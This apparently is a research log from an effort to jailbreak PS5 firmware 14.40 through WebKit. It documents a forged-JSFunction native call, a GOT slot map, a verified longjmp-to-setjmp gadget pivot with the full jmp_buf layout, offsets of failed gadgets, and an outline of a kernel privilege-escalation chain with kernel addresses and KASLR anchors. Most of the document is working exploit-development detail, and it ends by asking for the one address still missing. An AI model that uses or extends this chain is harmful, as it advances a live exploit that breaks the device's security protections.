# 14.40 control flow: JSC native-call → GOT map → longjmp pivot → sleep (2026-12-22)

Everything below was measured on a retail PS5, firmware **26.08-14.40.00**
(WebKit 616.1.27.211.1, JIT/Wasm off, XOM) via the `p1165`–`p1183` probes.
Raw beacons: `EVIDENCE.md` (appended) / server console.

---

## 0. TL;DR

| step | status |
|---|---|
| `m_function` native call with `rdi = m_scope` (forged JSFunction) | ✅ console-verified |
| 14.40 GOT slot map (`longjmp`, `setjmp`, `sleep`, …) | ✅ derived + behaviour-tested |
| **`longjmp` → `G1` (`setjmp+0x1b`) → `sleep` hang** (RIP/RSP/rdi control) | ✅ **console-verified (hang)** |
| 14.23 `w18`-relative LLInt gadget table on 14.40 | ❌ crashes |
| 14.10/14.20 uniform-shift (V-derived) gadget table on 14.40 | ❌ crashes |
| `.text` gadget anchor for 14.40 | ❌ **missing — the current wall** |
| kernel stage | ⏳ public 14.20/14.23 chain is data-only and portable; needs the gadget anchor |

**The 14.40 `.text` is a real recompile/relink, not a uniform shift** — every
derived-address table tried so far lands on invalid code. We do have a working
`longjmp` pivot with a `pop rdi` gadget (G1) on the unmodified `setjmp`/`longjmp`.

---

## 1. The native-call contract (`m_function`, rdi = m_scope)

`JSFunction` fields (14.40): `m_scope` `+0x10`, `m_executableOrRareData` `+0x18`
(the `NativeExecutable`), whose `m_function` is `+0x28`.

Swapping `m_function` makes the LLInt `nativeCallTrampoline` call
`[exe+0x28](rdi = m_scope, rsi = cfr, rdx = exe)`:

- pre-call: `vm = [m_scope + 0x38]` must be the real VM pointer, and
  `[vm + 0x28]` (VM exception) must be 0. `m_scope` must therefore be a
  **writable** buffer with `+0x38 = vm`;
- post-call: the trampoline reloads `m_scope = [callee+0x10]`, then
  `vm = [m_scope+0x38]`, and does `btpnz VM::m_exception`.
  So `m_scope` must still be our buffer after the call.

Verified: `m_scope = GO-copy`, `m_function` = original `Math.cos` → returns 1
(`p1165` TA); `m_function = wk_ret` returns cleanly (`p1165` TB). A JSGlobalObject
copy at `m_scope` works for the trampoline check.

## 2. 14.40 GOT map (errno-anchored index `i`)

`errno` GOT slot is at `module + 0x33523c0` (`module = V − 0x324db68`, V = leaked
CSSFontFace vtable). `i` is the slot offset from `errno` in qwords:

| `i` | symbol | evidence |
|---:|---|---|
| 0 | `__error` (errno) | `lkb = val − 0xf890`; `getpid = lkb + 0x1ba50` works |
| 1 | `getpid` | called; `lkb+0x1ba50` (14.00 stub table) |
| 333 / 335 / 336 | `mprotect` candidates | low-12 `0xc10` / `0x760` (14.00-observed `mprotect` low-12) / `lkb+0x1cb80` from the 14.00 stub table |
| 379 | `sleep` | used in the working hang chain (low-12 `0x850`) |
| **635** | **`longjmp`** | **p1178 hang** (`longjmp→G1→sleep`), see §3 |
| **640** | **`setjmp`** | **`setjmp+0x1b` = G1 works** (pop rdi / capture / xor eax / ret) |
| 1218–1221 | memcpy/memset neighbourhood | not needed |

The full GOT window `i = −0x80 .. 0x900` (2432 slots, 1360 library pointers) was
dumped in `p1175`; it is laid out in per-module blocks.

**Cross-check with the 14.23 map** (ZigZagBoi1 PR #412): 14.23 payload slot `p`
maps roughly to `i = p − 14` for the low slots (`p14 __error → i0`, `p15 getpid →
i1`, `p13 close → i−1`); but the **longjmp/setjmp pair is shifted −15** on 14.40
(14.23 `p664/p669 = i650/i655` → 14.40 **i635/i640**). The 14.00 low-12
signatures (`longjmp 0xf20`, `setjmp 0x530`) do **not** carry: `i=652/657` (the
only 5-apart f20/530 pair) returned when called as longjmp (`p1182`).

Sweep evidence: `p1178` swept `i = 620..720` as the longjmp candidate with a
`G1 = got[i+5]+0x1b` chain; `i = 620..634` returned or crashed; **`i = 635` hung**
(no beacon for minutes, "This page isn't responding"); the sweep stopped there.

## 3. The working pivot: longjmp → G1 → sleep

`p1178` at `i=635`:

```
jmp_buf @ J (same layout as 14.23):
  +0x00 RIP   = G1 = GOT[640] + 0x1b = setjmp+0x1b
  +0x08 RBX   = 0
  +0x10 RSP   = J+0x200
  +0x18 RBP   = 0
  +0x20 R12   = 0 ... +0x30 R14 = 0
  +0x38 R15   = vm            (also the trampoline's m_scope+0x38 pre-read)
  +0x40 FCW   = 0x037f
  +0x44 MXCSR = 0x1f80
  +0x48 ..    = 0 (sigmask)
[J+0x200] = J+0x300      (rdi for G1)
[J+0x208] = GOT[379]     (sleep)
m_scope = J ; m_function = GOT[635] ; Math.cos(0)
```

`longjmp` restores RIP/RSP/RBX/RBP/R12–R15/FCW/MXCSR (it does **not** restore
RDI/RSI/RDX), jumps to **G1 = setjmp+0x1b**:

```
G1: pop rdi; mov rcx,rdi; mov rdx,[rsp]; mov [rcx],rdx; mov [rcx+8],rbx;
    mov [rcx+0x10],rsp; mov [rcx+0x18],rbp; mov [rcx+0x20],r12; ...
    mov [rcx+0x38],r15; fnstcw [rcx+0x40]; stmxcsr [rcx+0x44]; xor eax,eax; ret
```

→ pops `rdi = J+0x300`, returns to `[rsp] = sleep` → `sleep(low32(J+0x300))`
(hundreds of millions of seconds) → **page hangs** ("This page isn't responding";
no crash banner, no further beacons — the expected success signal).

This is the same chain shape as the 14.23 finding (PR #412), with the 14.40 GOT
indices. `G1`, `setjmp+0x48` (`xor eax,rax; ret`) and `setjmp+0x4c` (`ret`) live in
libc's `setjmp` and were shown by PR #412 to transfer across libc versions.

### 3.1 Confirmation that got[635] really is longjmp (p1184)

`p1184` repeats the p1178 call (`m_scope = J`, `m_function = GOT[635]`, same
`+0x38=vm`) but forges `jmp_buf+0x00` (RIP) = **`0x4141414141414141`** (written as
a double → stored as `0x4141414141414000`, still non-canonical → fault).
**Outcome: WebContent crashed every time ("out of memory" banner).**
→ `longjmp` honoured our forged jmp_buf and jumped to the invalid RIP.

Combined with `p1179`/`p1180`/`p1183` (same longjmp + same G1, different post-G1
target → OOM) and `p1178` (same → `sleep` → hang), the chain
**longjmp → G1 → sleep** is established; `p1185` (G1 → `getpid` (returns) →
invalid ret) pins the hang specifically on the `sleep` call.

## 4. Gadget hypotheses tested → all fail (negative results)

| address tried | basis | probe | result |
|---|---|---|---|
| `RAXG = w18+21452` (`mov eax,ebx; pop rbx; pop r14; pop rbp; ret`) | 14.23 w18 table | p1179 | **OOM crash** |
| `RA10 = w18−110324` (in-blob: `mov rax,0xa; mov rsp,rbp; pop rbp; ret`) | 14.23 w18 table | p1183 | **OOM crash** |
| `pop_rdi = V−0x323CDE6` | 14.10 RVA + uniform shift | p1181 | **OOM crash** |
| `wk_pivot = V−0x7AD47A` | 14.10 RVA + uniform shift | p1173 | **OOM crash** |
| `wk_capture = V−0x7AD49D` | 14.10 RVA + uniform shift | p1165 TC | **OOM crash** |
| `store_rax = V−0x322D0E9` | 14.10 RVA + uniform shift | p1166 | **OOM crash** |
| `longjmp = GOT[652]`, `setjmp = GOT[657]` | 14.00 low-12 sign fixed | p1182 | returned (not longjmp) |
| `m_scope`-only `eval` / fake-JSGlobalObject method-table call | alternate | p1170–p1172 | OOM crash (unresolved) |

**Why the uniform shift is dead:** `w18 = rd(NativeExecutable+0x18)` is a
*measured* code pointer. `w18 = V − 0x77A67F`, i.e. **w18 RVA = 0x2ad34e9**
(14.23: `0x2ad4cc9`; difference −0x17E0), while `wk_ret` low-14 is `0x1c20`
(14.23 `0x1750`, +0x4D0). A uniform `.text` shift would have given
`w18 = V − 0x7909CF` (low-14 `0x1199`). It does not match. 14.40 `.text` is
recompiled, not moved as a block.

`G1` and the `setjmp` internals are **libc** (not `.text`), and they do transfer;
the missing piece is one `.text` anchor.

## 5. Kernel stage — what the public chains say (2026-12-22)

- **ZigZagBoi1 PR #415** (merged 2026-12-22, `payloads/14.20-full/`, PS5 Pro) is a
  fully verified **14.20** chain; **PR #417** is the same code for **14.23**
  (open, one cold run). Also mirrored as `BreadJS/elnino` (14.22/14.23).
- It is a **data-only kernel patch chain — no kernel-text ROP/gadgets**:
  `CSSFontFace UAF → SROP loop (getcontext 421 + sigreturn 417, syscall trampoline
  mprotect GOT+7) → GPU stale-PTE → fd-table reclaim → fake pipe kernel R/W →
  ucred (uid=0) → security_flags write → SceShellUI fd swap → jitshm → elfldr`.
- Kernel addresses are link-time globals + a per-boot KASLR slide from leaked
  pointers:
  - `security_flags 0xffffffff81c94064`, `allproc 0xffffffff837c9ea0`,
    `gvmspace 0xffffffff83dea570`, `kdata_base 0xffffffff80ef0000`,
  - slide anchors `pipe_ops 0xffffffff8277f7d0`, `cr_prison 0xffffffff82e36fe0`.
  - 14.23 live dump (`Blitzedzz-3/ps5-14.23-kernel-rw`, 2026-12-22) confirms all
    14.22 offsets unchanged.
- **14.40** (kernel **r231030**, Nov 25 2026): no public kernel dump/exploit.
  EchoStretch's open `ps5-payload-dev/sdk` PR #94 adds `case 0x14400000` /
  `0x14420000` with the **same data offsets** (unmerged, untested). Data offsets
  plausibly carry.
- **Port requirements from the WebProcess**: the SROP harness needs
  `pop_rdi / pop_rsi / pop_rax / store_rax / ret` + `longjmp` (available) — and
  the `.text` gadgets (missing). 14.23's #412 reports its `sigreturn(417)`
  attempts OOM (unresolved), so don't assume 417 works on 14.40 either.

## 6. What is needed to unblock (single ask)

One 14.40 `.text` anchor would do — e.g. the 14.40 `libSceNKWebKit.sprx` `.text`
dump, or the 14.40 RVA of `nativeCallTrampoline` (we have `w18 = V − 0x77A67F`),
or **any confirmed 14.40 gadget address** (`pop rdi; ret`, `mov rsp,rdi; ret`, …).
With the `.text` we can (a) rebuild the gadget table, (b) rebuild the 14.20 SROP
harness, (c) start the data-only kernel stages above.

See [ASK-14.40.md](ASK-14.40.md) for a paste-ready message, and issue #2 / the
new issue for the public thread.
